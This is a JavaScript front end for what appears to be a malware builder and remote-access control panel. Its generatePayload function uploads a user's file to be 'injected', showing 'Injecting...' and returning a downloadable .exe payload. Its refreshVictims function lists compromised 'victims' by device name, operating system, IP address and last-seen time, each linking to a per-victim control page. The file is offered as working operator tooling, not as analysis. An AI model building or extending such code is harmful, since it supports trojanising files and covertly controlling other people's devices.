// Navigation
function showSection(id) {
    document.querySelectorAll('section').forEach(s => s.classList.add('hidden'));
    document.getElementById(id).classList.remove('hidden');
    
    document.querySelectorAll('.nav-btn').forEach(b => b.classList.remove('active'));
    event.currentTarget.classList.add('active');

    if(id === 'dashboard') refreshVictims();
}

// Generator Logic
async function generatePayload() {
    const fileInput = document.getElementById('fileInput');
    const progressBar = document.getElementById('progressBar');
    const btn = document.getElementById('generateBtn');
    const downloadArea = document.getElementById('downloadArea');

    if (!fileInput.files[0]) return alert("Please select a file first.");

    // Reset UI
    downloadArea.classList.add('hidden');
    progressBar.style.width = '0%';
    btn.disabled = true;
    btn.innerText = "Injecting...";

    const formData = new FormData();
    formData.append('file', fileInput.files[0]);

    try {
        // Simulate progress for UX
        let width = 0;
        const interval = setInterval(() => {
            width += 5;
            if(width > 90) clearInterval(interval);
            progressBar.style.width = width + '%';
        }, 100);

        // Call Backend
        const response = await fetch('/upload', {
            method: 'POST',
            body: formData
        });

        clearInterval(interval);
        progressBar.style.width = '100%';

        if (response.ok) {
            const data = await response.json();
            // Setup download link
            const link = document.getElementById('downloadLink');
            link.href = data.downloadUrl; // e.g., /payloads/12345.exe
            
            downloadArea.classList.remove('hidden');
            btn.innerText = "Generate Another";
            btn.disabled = false;
        } else {
            throw new Error('Injection failed');
        }
    } catch (error) {
        alert("Error generating payload: " + error.message);
        btn.disabled = false;
        btn.innerText = "Try Again";
    }
}

// Dashboard Logic
async function refreshVictims() {
    try {
        const res = await fetch('/victims');
        const victims = await res.json();
        
        const list = document.getElementById('victimList');
        const countSpan = document.getElementById('victimCount');
        
        countSpan.innerText = victims.length;

        if (victims.length === 0) {
            list.innerHTML = '<div class="empty-state">No victims connected yet.</div>';
            return;
        }

        list.innerHTML = victims.map(v => `
            <div class="victim-card" onclick="location.href='/control/${v._id}'">
                <div style="display:flex; justify-content:space-between;">
                    <strong>${v.name || 'Unknown Device'}</strong>
                    <span class="status-dot ${v.status === 'Active' ? 'green' : 'gray'}"></span>
                </div>
                <small style="color:#9ca3af">${v.os} • IP: ${v.ip}</small>
                <br><small style="color:#666">Last seen: ${new Date(v.lastSeen).toLocaleTimeString()}</small>
            </div>
        `).join('');

    } catch (err) {
        console.error("Failed to load victims", err);
    }
}
